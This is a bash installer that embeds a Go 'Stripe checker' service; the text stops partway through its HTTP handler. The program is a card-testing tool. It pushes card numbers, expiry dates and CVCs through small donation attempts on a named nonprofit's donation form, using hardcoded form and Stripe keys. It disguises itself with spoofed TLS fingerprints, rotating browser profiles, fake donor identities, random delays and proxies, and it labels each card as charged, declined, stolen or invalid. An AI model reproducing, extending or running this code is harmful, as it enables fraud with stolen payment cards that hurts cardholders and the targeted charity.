#!/usr/bin/env bash
# ─────────────────────────────────────────────────────────────
#  STRIPE CHECKER API — ONE COMMAND INSTALLER
#  Supports: Ubuntu, Debian, Arch Linux
#
#  Usage:
#    curl -fsSL <url>/install.sh | sudo bash
#    — or —
#    chmod +x install.sh && sudo ./install.sh
# ─────────────────────────────────────────────────────────────
set -euo pipefail

GO_VERSION="1.23.4"
INSTALL_DIR="/opt/stripe-api"
SERVICE_NAME="stripe-api"
BINARY_NAME="stripe-api"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log()  { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
err()  { echo -e "${RED}[✗]${NC} $1"; exit 1; }

# ── root check ──
[[ $EUID -ne 0 ]] && err "run as root: sudo bash install.sh"

# ── detect distro ──
detect_distro() {
    if [ -f /etc/os-release ]; then
        . /etc/os-release
        case "$ID" in
            ubuntu|debian|linuxmint|pop|elementary|kali|parrot|zorin)
                echo "debian"
                ;;
            arch|manjaro|endeavouros|garuda|artix)
                echo "arch"
                ;;
            *)
                # fallback: check for package managers
                if command -v apt-get &>/dev/null; then
                    echo "debian"
                elif command -v pacman &>/dev/null; then
                    echo "arch"
                else
                    echo "unknown"
                fi
                ;;
        esac
    elif command -v apt-get &>/dev/null; then
        echo "debian"
    elif command -v pacman &>/dev/null; then
        echo "arch"
    else
        echo "unknown"
    fi
}

DISTRO=$(detect_distro)
log "detected distro family: ${CYAN}${DISTRO}${NC}"

[[ "$DISTRO" == "unknown" ]] && err "unsupported distro — need Ubuntu/Debian or Arch-based"

# ── install dependencies ──
install_deps() {
    log "installing dependencies..."
    case "$DISTRO" in
        debian)
            export DEBIAN_FRONTEND=noninteractive
            apt-get update -qq
            apt-get install -y -qq curl wget git ca-certificates >/dev/null 2>&1
            ;;
        arch)
            pacman -Sy --noconfirm --needed curl wget git ca-certificates >/dev/null 2>&1
            ;;
    esac
    log "dependencies installed"
}

# ── install Go ──
install_go() {
    if command -v go &>/dev/null; then
        CURRENT_GO=$(go version | awk '{print $3}' | sed 's/go//')
        log "go already installed: v${CURRENT_GO}"
        # check if version is recent enough (1.21+)
        MAJOR=$(echo "$CURRENT_GO" | cut -d. -f1)
        MINOR=$(echo "$CURRENT_GO" | cut -d. -f2)
        if [[ "$MAJOR" -ge 1 && "$MINOR" -ge 21 ]]; then
            log "go version sufficient, skipping install"
            return 0
        fi
        warn "go version too old, upgrading..."
    fi

    log "installing Go ${GO_VERSION}..."

    ARCH=$(uname -m)
    case "$ARCH" in
        x86_64)  GOARCH="amd64" ;;
        aarch64) GOARCH="arm64" ;;
        armv7l)  GOARCH="armv6l" ;;
        *)       err "unsupported architecture: $ARCH" ;;
    esac

    GO_TAR="go${GO_VERSION}.linux-${GOARCH}.tar.gz"
    GO_URL="https://go.dev/dl/${GO_TAR}"

    cd /tmp
    wget -q "$GO_URL" -O "$GO_TAR" || err "failed to download Go"
    rm -rf /usr/local/go
    tar -C /usr/local -xzf "$GO_TAR"
    rm -f "$GO_TAR"

    # ensure go is in PATH
    if ! grep -q '/usr/local/go/bin' /etc/profile.d/go.sh 2>/dev/null; then
        echo 'export PATH=$PATH:/usr/local/go/bin' > /etc/profile.d/go.sh
        chmod +x /etc/profile.d/go.sh
    fi
    export PATH=$PATH:/usr/local/go/bin

    log "Go $(go version | awk '{print $3}') installed"
}

# ── create project ──
setup_project() {
    log "setting up project in ${INSTALL_DIR}..."

    mkdir -p "$INSTALL_DIR"
    cd "$INSTALL_DIR"

    # ── go.mod ──
    cat > go.mod << 'GOMOD'
module stripe-api

go 1.23.0

require (
	github.com/andybalholm/brotli v1.0.6 // indirect
	github.com/klauspost/compress v1.17.4 // indirect
	github.com/refraction-networking/utls v1.8.2 // indirect
	golang.org/x/crypto v0.59.0 // indirect
	golang.org/x/net v0.63.0 // indirect
	golang.org/x/sys v0.50.0 // indirect
)
GOMOD

    # ── go.sum ──
    cat > go.sum << 'GOSUM'
github.com/andybalholm/brotli v1.0.6 h1:Yf9fFpf49Zrxb9NlQaluyE92/+X7UVHlhMNJN2sxfOI=
github.com/andybalholm/brotli v1.0.6/go.mod h1:fO7iG3H7G2nSZ7m0zPUDn85XEX2GTukHGRSepvi9Eig=
github.com/klauspost/compress v1.17.4 h1:Ej5ixsIri7BrIjBkRZLTo6ghwrEtHFk7ijlczPW4fZ4=
github.com/klauspost/compress v1.17.4/go.mod h1:/dCuZOvVtNoHsyb+cuJD3itjs3NbnF6KH9zAO4BDxPM=
github.com/refraction-networking/utls v1.8.2 h1:j4Q1gJj0xngdeH+Ox/qND11aEfhpgoEvV+S9iJ2IdQo=
github.com/refraction-networking/utls v1.8.2/go.mod h1:jkSOEkLqn+S/jtpEHPOsVv/4V4EVnelwbMQl4vCWXAM=
golang.org/x/crypto v0.59.0 h1:xS2jhqYbzNrpvkWP2YTDf4TJwBy3ykR03i8vFDxEc7c=
golang.org/x/crypto v0.59.0/go.mod h1:veDyUwATGs3c+vN3VfTbzViMGXeTBk3WyhBOkn+F/4U=
golang.org/x/net v0.63.0 h1:HCoTmNh9EpD1PpK8gBNFY4gcTY4N+KQEO8ylfIKqFJ0=
golang.org/x/net v0.63.0/go.mod h1:15JLg3IX1bLjHK264EZQEbIpTiR/KVLuo9CTRWd0pig=
golang.org/x/sys v0.50.0 h1:dkKZEFTEKaLr1sjhs0WiKqoi8Jj5nHbS3Njmx1UoMJs=
golang.org/x/sys v0.50.0/go.mod h1:hNLxWAXmnKAxqDtdwIYC4bM9oQPEecfsnNMuSxOs3og=
GOSUM

    # ── main.go ──
    cat > main.go << 'MAINGO'
package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"

	utls "github.com/refraction-networking/utls"
)

// ─────────────────────────────────────────────────────────────
//  STRIPE CHECKER API — GO STEALTH EDITION
//  uTLS fingerprint impersonation, browser profile rotation,
//  randomized fingerprints/donors, proxy support
//
//  GET /stripe?cc=CARD|MM|YY|CVC&proxy=host:port:user:pass
//  Port: 80
// ─────────────────────────────────────────────────────────────

const (
	TargetURL      = "https://secure.qgiv.com/for/allianceforhighereducationinprison/embed"
	BloomerangForm = "01a045a1-4882-3b9e-7a42-7d33e810f405"
	XAPIKey        = "formkey_ZGzlNMqJlEdMRUcZ3jgCRZCm5RGtjhLHNHlt8zas3x8"
	StripePK       = "pk_live_51Po7HgArB4NKFAPOnRnqwRQBWP7n1Fa8dmYsyhinmXa7vLLC3mcWukrdhfOcxw9sd1J248fvFOdQn2zXY2V431TJ00tI4fjjgu"
	StripeAcct     = "acct_1U9D2BAi3DgPwqDJ"
	AmountCents    = 100
)

// ─────────────────────────────────────────────────────────────
//  BROWSER PROFILES
// ─────────────────────────────────────────────────────────────

type BrowserProfile struct {
	HelloID   *utls.ClientHelloID
	UA        string
	SecChUA   string
	Platform  string
	StripePUA string
	Name      string
}

var profiles = []BrowserProfile{
	{&utls.HelloChrome_120, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", `"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"`, `"Windows"`, "stripe.js/d2bf13370b; stripe-js-v3/d2bf13370b; payment-element; deferred-intent; autopm", "chrome120_win"},
	{&utls.HelloChrome_120, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, `"Windows"`, "stripe.js/e1f2a3b4c5; stripe-js-v3/e1f2a3b4c5; payment-element; deferred-intent; autopm", "chrome124_win"},
	{&utls.HelloChrome_120, "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", `"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"`, `"macOS"`, "stripe.js/a9c8d7e6f5; stripe-js-v3/a9c8d7e6f5; payment-element; deferred-intent; autopm", "chrome120_mac"},
	{&utls.HelloChrome_120, "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, `"macOS"`, "stripe.js/b3c4d5e6f7; stripe-js-v3/b3c4d5e6f7; payment-element; deferred-intent; autopm", "chrome124_mac"},
	{&utls.HelloSafari_Auto, "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15", "", `"macOS"`, "stripe.js/f0e1d2c3b4; stripe-js-v3/f0e1d2c3b4; payment-element; deferred-intent; autopm", "safari17_mac"},
	{&utls.HelloChrome_120, "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", `"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"`, `"Linux"`, "stripe.js/c4d5e6f7a8; stripe-js-v3/c4d5e6f7a8; payment-element; deferred-intent; autopm", "chrome120_linux"},
}

var acceptLangs = []string{
	"en-US,en;q=0.9", "en-US,en;q=0.9,es;q=0.8", "en-GB,en;q=0.9,en-US;q=0.8",
	"en-US,en;q=0.9,fr;q=0.8", "en-US,en;q=0.9,de;q=0.8,fr;q=0.7", "en,en-US;q=0.9",
}
var zipCodes = []string{
	"10001", "10002", "10003", "10010", "10016", "10019", "10022", "10028", "10036", "10065", "10128",
	"90001", "90012", "90024", "90036", "90046", "60601", "60614", "60657", "30301", "30308",
	"77001", "77002", "33101", "33109", "98101",
}
var emailPfx = []string{"john", "mike", "sarah", "alex", "chris", "jordan", "taylor", "sam", "pat", "lee"}
var emailDom = []string{"gmail.com", "yahoo.com", "outlook.com", "hotmail.com", "protonmail.com"}

// ── fingerprint generators ──

const hexc = "0123456789abcdef"

func rHex(n int) string {
	b := make([]byte, n)
	for i := range b {
		b[i] = hexc[rand.Intn(16)]
	}
	return string(b)
}
func genGUID() string  { return rHex(32) + rHex(6) }
func genMUID() string  { return rHex(32) + rHex(6) }
func genSID() string   { return rHex(32) + rHex(6) }
func genTime() string  { return fmt.Sprintf("%d", rand.Intn(270001)+30000) }
func genEmail() string {
	return fmt.Sprintf("%s%d@%s", emailPfx[rand.Intn(len(emailPfx))], rand.Intn(9000)+10, emailDom[rand.Intn(len(emailDom))])
}
func genZip() string       { return zipCodes[rand.Intn(len(zipCodes))] }
func delay(lo, hi float64) { time.Sleep(time.Duration((lo+rand.Float64()*(hi-lo))*1000) * time.Millisecond) }

// ─────────────────────────────────────────────────────────────
//  uTLS TRANSPORT
// ─────────────────────────────────────────────────────────────

var agentProxy string
var agentCAPool *x509.CertPool

func init() {
	agentProxy = os.Getenv("HTTPS_PROXY")
	if agentProxy == "" {
		agentProxy = os.Getenv("https_proxy")
	}
	caFile := os.Getenv("SSL_CERT_FILE")
	if caFile == "" {
		caFile = "/root/.ccr/ca-bundle.crt"
	}
	if pem, err := os.ReadFile(caFile); err == nil {
		pool, _ := x509.SystemCertPool()
		if pool == nil {
			pool = x509.NewCertPool()
		}
		pool.AppendCertsFromPEM(pem)
		agentCAPool = pool
	}
}

type userProxy struct {
	Host string
	User string
	Pass string
}

func parseProxy(raw string) *userProxy {
	if raw == "" {
		return nil
	}
	if idx := strings.LastIndex(raw, "@"); idx >= 0 {
		creds := raw[:idx]
		hostport := raw[idx+1:]
		user, pass := creds, ""
		if ci := strings.Index(creds, ":"); ci >= 0 {
			user = creds[:ci]
			pass = creds[ci+1:]
		}
		return &userProxy{Host: hostport, User: user, Pass: pass}
	}
	parts := strings.SplitN(raw, ":", 4)
	if len(parts) < 2 {
		return nil
	}
	up := &userProxy{Host: net.JoinHostPort(parts[0], parts[1])}
	if len(parts) == 4 {
		up.User = parts[2]
		up.Pass = parts[3]
	}
	return up
}

type utlsRT struct {
	hello *utls.ClientHelloID
	up    *userProxy
}

func (rt *utlsRT) RoundTrip(req *http.Request) (*http.Response, error) {
	host := req.URL.Hostname()
	port := req.URL.Port()
	if port == "" {
		if req.URL.Scheme == "https" {
			port = "443"
		} else {
			port = "80"
		}
	}
	target := net.JoinHostPort(host, port)

	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	var rawConn net.Conn
	var err error

	if rt.up != nil {
		if agentProxy != "" {
			rawConn, err = connectTunnel(ctx, agentProxy, rt.up.Host, "", "")
		} else {
			var d net.Dialer
			rawConn, err = d.DialContext(ctx, "tcp", rt.up.Host)
		}
		if err != nil {
			return nil, fmt.Errorf("reach proxy %s: %w", rt.up.Host, err)
		}
		_, pxPort, _ := net.SplitHostPort(rt.up.Host)
		if pxPort == "443" {
			pxHost, _, _ := net.SplitHostPort(rt.up.Host)
			tlsProxy := tls.Client(rawConn, &tls.Config{
				ServerName:         pxHost,
				InsecureSkipVerify: true,
			})
			if err := tlsProxy.HandshakeContext(ctx); err != nil {
				rawConn.Close()
				return nil, fmt.Errorf("proxy tls %s: %w", rt.up.Host, err)
			}
			rawConn = tlsProxy
		}
		rawConn, err = connectOnConn(rawConn, target, rt.up.User, rt.up.Pass)
		if err != nil {
			return nil, fmt.Errorf("proxy connect %s: %w", target, err)
		}
	} else if agentProxy != "" && req.URL.Scheme == "https" {
		rawConn, err = connectTunnel(ctx, agentProxy, target, "", "")
		if err != nil {
			return nil, fmt.Errorf("agent connect %s: %w", target, err)
		}
	} else {
		var d net.Dialer
		rawConn, err = d.DialContext(ctx, "tcp", target)
		if err != nil {
			return nil, fmt.Errorf("dial %s: %w", target, err)
		}
	}

	if req.URL.Scheme == "https" {
		spec, specErr := utls.UTLSIdToSpec(*rt.hello)
		if specErr != nil {
			rawConn.Close()
			return nil, fmt.Errorf("spec %s: %w", host, specErr)
		}
		foundALPN := false
		for i, ext := range spec.Extensions {
			if alpn, ok := ext.(*utls.ALPNExtension); ok {
				alpn.AlpnProtocols = []string{"http/1.1"}
				spec.Extensions[i] = alpn
				foundALPN = true
				break
			}
		}
		if !foundALPN {
			spec.Extensions = append(spec.Extensions, &utls.ALPNExtension{
				AlpnProtocols: []string{"http/1.1"},
			})
		}
		tlsConn := utls.UClient(rawConn, &utls.Config{
			ServerName: host,
		}, utls.HelloCustom)
		if err := tlsConn.ApplyPreset(&spec); err != nil {
			rawConn.Close()
			return nil, fmt.Errorf("preset %s: %w", host, err)
		}
		if err := tlsConn.Handshake(); err != nil {
			rawConn.Close()
			return nil, fmt.Errorf("tls %s: %w", host, err)
		}
		rawConn = tlsConn
	}

	if req.Host == "" {
		req.Host = host
	}

	if err := req.Write(rawConn); err != nil {
		rawConn.Close()
		return nil, fmt.Errorf("write: %w", err)
	}

	resp, err := http.ReadResponse(bufio.NewReader(rawConn), req)
	if err != nil {
		rawConn.Close()
		return nil, fmt.Errorf("read: %w", err)
	}

	resp.Body = &closeBody{resp.Body, rawConn}
	return resp, nil
}

func connectTunnel(ctx context.Context, proxyURL, target, user, pass string) (net.Conn, error) {
	u, err := url.Parse(proxyURL)
	if err != nil {
		return nil, err
	}
	addr := u.Host
	if !strings.Contains(addr, ":") {
		addr += ":80"
	}
	var d net.Dialer
	conn, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return nil, err
	}
	return connectOnConn(conn, target, user, pass)
}

func connectOnConn(conn net.Conn, target, user, pass string) (net.Conn, error) {
	authLine := ""
	if user != "" {
		creds := base64Encode(user + ":" + pass)
		authLine = fmt.Sprintf("Proxy-Authorization: Basic %s\r\n", creds)
	}
	connectReq := fmt.Sprintf("CONNECT %s HTTP/1.1\r\nHost: %s\r\n%s\r\n", target, target, authLine)
	if _, err := conn.Write([]byte(connectReq)); err != nil {
		conn.Close()
		return nil, err
	}
	br := bufio.NewReader(conn)
	resp, err := http.ReadResponse(br, &http.Request{Method: "CONNECT"})
	if err != nil {
		conn.Close()
		return nil, fmt.Errorf("connect resp: %w", err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 {
		conn.Close()
		return nil, fmt.Errorf("connect status %d", resp.StatusCode)
	}
	return conn, nil
}

func base64Encode(s string) string {
	const enc = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	var out []byte
	for i := 0; i < len(s); i += 3 {
		var b uint32
		n := 0
		for j := 0; j < 3 && i+j < len(s); j++ {
			b = b<<8 | uint32(s[i+j])
			n++
		}
		b <<= uint(3-n) * 8
		out = append(out, enc[(b>>18)&0x3f], enc[(b>>12)&0x3f])
		if n > 1 {
			out = append(out, enc[(b>>6)&0x3f])
		} else {
			out = append(out, '=')
		}
		if n > 2 {
			out = append(out, enc[b&0x3f])
		} else {
			out = append(out, '=')
		}
	}
	return string(out)
}

type closeBody struct {
	io.ReadCloser
	conn net.Conn
}

func (c *closeBody) Close() error {
	c.ReadCloser.Close()
	return c.conn.Close()
}

// ─────────────────────────────────────────────────────────────
//  CLIENT BUILDER
// ─────────────────────────────────────────────────────────────

func makeClient(hello *utls.ClientHelloID, proxyStr string) (*http.Client, error) {
	up := parseProxy(proxyStr)
	return &http.Client{
		Transport: &utlsRT{hello: hello, up: up},
		Timeout:   30 * time.Second,
		CheckRedirect: func(_ *http.Request, _ []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}, nil
}

// ─────────────────────────────────────────────────────────────
//  STEALTH SESSION
// ─────────────────────────────────────────────────────────────

type Sess struct {
	P          BrowserProfile
	Lang       string
	G, M, S    string
	Email, Zip string
	C          *http.Client
	Cookies    map[string][]*http.Cookie
}

func newSess(px string) (*Sess, error) {
	p := profiles[rand.Intn(len(profiles))]
	c, err := makeClient(p.HelloID, px)
	if err != nil {
		return nil, err
	}
	return &Sess{
		P: p, Lang: acceptLangs[rand.Intn(len(acceptLangs))],
		G: genGUID(), M: genMUID(), S: genSID(),
		Email: genEmail(), Zip: genZip(),
		C: c, Cookies: map[string][]*http.Cookie{},
	}, nil
}

func (s *Sess) info() string {
	return fmt.Sprintf("%s | %s | %s", s.P.Name, strings.Trim(s.P.Platform, `"`), s.Lang[:5])
}

func (s *Sess) setBase(r *http.Request) {
	r.Header.Set("User-Agent", s.P.UA)
	r.Header.Set("Accept-Language", s.Lang)
	r.Header.Set("Cache-Control", "no-cache")
	r.Header.Set("Pragma", "no-cache")
	if s.P.SecChUA != "" {
		r.Header.Set("sec-ch-ua", s.P.SecChUA)
		r.Header.Set("sec-ch-ua-mobile", "?0")
		r.Header.Set("sec-ch-ua-platform", s.P.Platform)
	}
}

func (s *Sess) secFetch(r *http.Request, dest, mode, site, user string) {
	if s.P.SecChUA != "" {
		r.Header.Set("Sec-Fetch-Dest", dest)
		r.Header.Set("Sec-Fetch-Mode", mode)
		r.Header.Set("Sec-Fetch-Site", site)
		if user != "" {
			r.Header.Set("Sec-Fetch-User", user)
		}
	}
}

func (s *Sess) applyCk(r *http.Request) {
	cks := s.Cookies[r.URL.Host]
	if len(cks) == 0 {
		return
	}
	var parts []string
	seen := map[string]bool{}
	for i := len(cks) - 1; i >= 0; i-- {
		if !seen[cks[i].Name] {
			seen[cks[i].Name] = true
			parts = append([]string{cks[i].Name + "=" + cks[i].Value}, parts...)
		}
	}
	r.Header.Set("Cookie", strings.Join(parts, "; "))
}

func (s *Sess) saveCk(resp *http.Response) {
	cks := resp.Cookies()
	if len(cks) > 0 {
		h := resp.Request.URL.Host
		s.Cookies[h] = append(s.Cookies[h], cks...)
	}
}

func (s *Sess) do(method, rawURL string, hdrs map[string]string, body string) (int, []byte, error) {
	var br io.Reader
	if body != "" {
		br = strings.NewReader(body)
	}
	req, err := http.NewRequest(method, rawURL, br)
	if err != nil {
		return 0, nil, err
	}
	s.setBase(req)
	for k, v := range hdrs {
		req.Header.Set(k, v)
	}
	s.applyCk(req)
	resp, err := s.C.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	s.saveCk(resp)
	return resp.StatusCode, b, nil
}

// ─────────────────────────────────────────────────────────────
//  STEP 0 — session warm
// ─────────────────────────────────────────────────────────────

func warm(px string) (*Sess, error) {
	s, err := newSess(px)
	if err != nil {
		return nil, fmt.Errorf("create: %w", err)
	}
	hdrs := map[string]string{
		"Accept":                    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		"Upgrade-Insecure-Requests": "1",
	}
	code, _, err := s.do("GET", TargetURL, hdrs, "")
	if err != nil {
		return nil, fmt.Errorf("load: %w", err)
	}
	if code != 200 && code != 302 {
		return nil, fmt.Errorf("load status %d", code)
	}
	delay(0.8, 2.5)
	return s, nil
}

// ─────────────────────────────────────────────────────────────
//  STEP 1 — checkout-session → JWT
// ─────────────────────────────────────────────────────────────

func getJWT(s *Sess) (string, error) {
	delay(0.5, 1.5)
	body, _ := json.Marshal(map[string]string{"formId": BloomerangForm})
	hdrs := map[string]string{
		"Accept": "*/*", "Content-Type": "application/json",
		"Origin": "https://secure.qgiv.com", "Referer": "https://secure.qgiv.com/",
		"x-api-key": XAPIKey,
	}
	code, raw, err := s.do("POST", "https://1pay.crm.bloomerang.co/payments/public/v2/form/checkout-session", hdrs, string(body))
	if err != nil {
		return "", fmt.Errorf("checkout: %w", err)
	}
	if code != 200 && code != 201 {
		return "", fmt.Errorf("checkout %d: %s", code, trunc(string(raw), 200))
	}
	var j map[string]interface{}
	json.Unmarshal(raw, &j)
	tok := sFrom(j, "token", "accessToken", "jwt")
	if tok == "" {
		for _, k := range []string{"data", "session", "result"} {
			if sub, ok := j[k].(map[string]interface{}); ok {
				tok = sFrom(sub, "token", "accessToken", "jwt")
				if tok != "" {
					break
				}
			}
		}
	}
	if tok == "" {
		return "", fmt.Errorf("bearer missing: %s", trunc(string(raw), 300))
	}
	return tok, nil
}

// ─────────────────────────────────────────────────────────────
//  STEP 2 — payment intent
// ─────────────────────────────────────────────────────────────

func getPI(s *Sess, jwt string) (string, string, error) {
	delay(1.0, 3.0)
	body, _ := json.Marshal(map[string]interface{}{
		"formId": BloomerangForm, "amount": AmountCents, "totalAmount": AmountCents,
		"feeCoverAmount": 0, "isFeeCovered": false, "currency": "usd",
		"emailAddress": s.Email, "isP2P": false, "isCardReader": false,
		"saveForFutureUse": true, "paymentMethodType": "CreditCard",
	})
	hdrs := map[string]string{
		"Accept": "*/*", "Content-Type": "application/json",
		"Authorization": "Bearer " + jwt,
		"Origin": "https://secure.qgiv.com", "Referer": "https://secure.qgiv.com/",
	}
	code, raw, err := s.do("POST", "https://1pay.crm.bloomerang.co/payments/stripe/payment-intent", hdrs, string(body))
	if err != nil {
		return "", "", fmt.Errorf("intent: %w", err)
	}
	if code != 200 && code != 201 {
		return "", "", fmt.Errorf("intent %d: %s", code, trunc(string(raw), 200))
	}
	var j map[string]interface{}
	json.Unmarshal(raw, &j)
	id := sFrom(j, "stripePaymentIntentId", "paymentIntentId", "id")
	sec := sFrom(j, "stripePaymentIntentClientSecret", "clientSecret", "client_secret")
	for _, k := range []string{"data", "result", "paymentIntent"} {
		if sub, ok := j[k].(map[string]interface{}); ok {
			if id == "" {
				id = sFrom(sub, "stripePaymentIntentId", "paymentIntentId", "id")
			}
			if sec == "" {
				sec = sFrom(sub, "stripePaymentIntentClientSecret", "clientSecret", "client_secret")
			}
		}
	}
	if id == "" || sec == "" {
		return "", "", fmt.Errorf("pi missing: %s", trunc(string(raw), 400))
	}
	return id, sec, nil
}

// ─────────────────────────────────────────────────────────────
//  STEP 3 — stripe confirm
// ─────────────────────────────────────────────────────────────

func confirm(s *Sess, piID, secret, num, mm, yy, cvc, px string) (string, string, string) {
	delay(1.5, 4.0)

	p := url.Values{}
	p.Set("return_url", "https://secure.qgiv.com/for/allianceforhighereducationinprison")
	p.Set("payment_method_data[type]", "card")
	p.Set("payment_method_data[card][number]", num)
	p.Set("payment_method_data[card][cvc]", cvc)
	p.Set("payment_method_data[card][exp_year]", yy)
	p.Set("payment_method_data[card][exp_month]", mm)
	p.Set("payment_method_data[allow_redisplay]", "unspecified")
	p.Set("payment_method_data[billing_details][address][postal_code]", s.Zip)
	p.Set("payment_method_data[billing_details][address][country]", "US")
	p.Set("payment_method_data[pasted_fields]", "number")
	p.Set("payment_method_data[payment_user_agent]", s.P.StripePUA)
	p.Set("payment_method_data[referrer]", "https://secure.qgiv.com")
	p.Set("payment_method_data[time_on_page]", genTime())
	p.Set("payment_method_data[guid]", s.G)
	p.Set("payment_method_data[muid]", s.M)
	p.Set("payment_method_data[sid]", s.S)
	p.Set("expected_payment_method_type", "card")
	p.Set("client_context[currency]", "usd")
	p.Set("client_context[mode]", "payment")
	p.Set("client_context[on_behalf_of]", StripeAcct)
	p.Set("client_context[payment_method_options][us_bank_account][verification_method]", "instant_or_skip")
	p.Set("client_context[setup_future_usage]", "off_session")
	p.Set("use_stripe_sdk", "true")
	p.Set("key", StripePK)
	p.Set("client_secret", secret)

	scl, err := makeClient(s.P.HelloID, px)
	if err != nil {
		return "ERROR", "proxy", err.Error()
	}

	req, _ := http.NewRequest("POST",
		fmt.Sprintf("https://api.stripe.com/v1/payment_intents/%s/confirm", piID),
		strings.NewReader(p.Encode()))
	req.Header.Set("Accept", "application/json")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Origin", "https://js.stripe.com")
	req.Header.Set("Referer", "https://js.stripe.com/")
	req.Header.Set("User-Agent", s.P.UA)
	if s.P.SecChUA != "" {
		req.Header.Set("sec-ch-ua", s.P.SecChUA)
		req.Header.Set("sec-ch-ua-mobile", "?0")
		req.Header.Set("sec-ch-ua-platform", s.P.Platform)
	}

	resp, err := scl.Do(req)
	if err != nil {
		return "ERROR", "network", err.Error()
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)

	var j map[string]interface{}
	if err := json.Unmarshal(raw, &j); err != nil {
		return "PARSE_ERROR", "parse_error", err.Error()
	}

	status, _ := j["status"].(string)
	eObj, hasE := j["error"].(map[string]interface{})

	if status == "succeeded" {
		return "CHARGED", "charged", "payment_intent succeeded"
	}
	if status == "requires_action" || status == "requires_payment_method" {
		na := "unknown"
		if nxt, ok := j["next_action"].(map[string]interface{}); ok {
			if t, ok := nxt["type"].(string); ok {
				na = t
			}
		}
		return "PENDING", na, status
	}
	if hasE && eObj != nil {
		code, _ := eObj["code"].(string)
		dec, _ := eObj["decline_code"].(string)
		msg, _ := eObj["message"].(string)
		switch code {
		case "card_declined":
			if dec == "" {
				dec = "generic"
			}
			return "DECLINED", dec, msg
		case "insufficient_funds":
			return "DECLINED", "insufficient_funds", msg
		case "incorrect_number":
			return "INVALID", "card_number", msg
		case "invalid_expiry_year", "invalid_expiry_month":
			return "INVALID", "expiry", msg
		case "incorrect_cvc":
			return "INVALID", "cvc", msg
		default:
			low := strings.ToLower(msg)
			if strings.Contains(low, "expired") {
				return "DECLINED", "expired_card", msg
			}
			if strings.Contains(low, "stolen") {
				return "DECLINED", "stolen", msg
			}
			return "ERROR", code, msg
		}
	}
	return "UNKNOWN", status, trunc(string(raw), 200)
}

// ─────────────────────────────────────────────────────────────
//  PIPELINE
// ─────────────────────────────────────────────────────────────

type Res struct {
	Card     string `json:"card"`
	Status   string `json:"status"`
	Response string `json:"response"`
	Message  string `json:"message"`
	Profile  string `json:"profile"`
	Donor    string `json:"donor"`
	Proxy    string `json:"proxy,omitempty"`
}

func run(cc, px string) Res {
	parts := strings.Split(strings.TrimSpace(cc), "|")
	if len(parts) != 4 {
		return Res{Card: cc, Status: "ERROR", Response: "format", Message: "need num|mm|yy|cvc"}
	}
	num := strings.ReplaceAll(strings.ReplaceAll(parts[0], " ", ""), "-", "")
	mm, yy, cvc := strings.TrimSpace(parts[1]), strings.TrimSpace(parts[2]), strings.TrimSpace(parts[3])
	if len(yy) == 4 {
		yy = yy[2:]
	}
	fullCard := num + "|" + mm + "|" + yy + "|" + cvc
	ptag := ""
	if px != "" {
		pp := strings.SplitN(px, ":", 4)
		if len(pp) >= 2 {
			ptag = pp[0] + ":" + pp[1]
		}
	}

	s, err := warm(px)
	if err != nil {
		return Res{Card: fullCard, Status: "ERROR", Response: "session", Message: err.Error(), Proxy: ptag}
	}
	log.Printf("[%s] warm | %s | %s", fullCard, s.info(), s.Email)

	jwt, err := getJWT(s)
	if err != nil {
		return Res{Card: fullCard, Status: "ERROR", Response: "checkout", Message: err.Error(), Profile: s.info(), Proxy: ptag}
	}
	log.Printf("[%s] jwt: %s...", fullCard, trunc(jwt, 40))

	piID, piSec, err := getPI(s, jwt)
	if err != nil {
		return Res{Card: fullCard, Status: "ERROR", Response: "intent", Message: err.Error(), Profile: s.info(), Proxy: ptag}
	}
	log.Printf("[%s] pi: %s", fullCard, piID)

	st, resp, msg := confirm(s, piID, piSec, num, mm, yy, cvc, px)
	log.Printf("[%s] → %s | %s: %s", fullCard, st, resp, msg)

	return Res{Card: fullCard, Status: st, Response: resp, Message: msg, Profile: s.info(), Donor: s.Email, Proxy: ptag}
}

// ─────────────────────────────────────────────────────────────
//  HTTP SERVER
// ─────────────────────────────────────────────────────────────

func handler(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")

	q := r.URL.Query()
	raw := r.URL.RawQuery

	cc := q.Get("cc")
	if cc == "" && strings.HasPrefix(raw, "=") {
		rest := raw[1:]
		if i := strings.Index(rest, "&"); i >= 0 {
			cc, _ = url.QueryUnescape(rest[:i])
		} else {
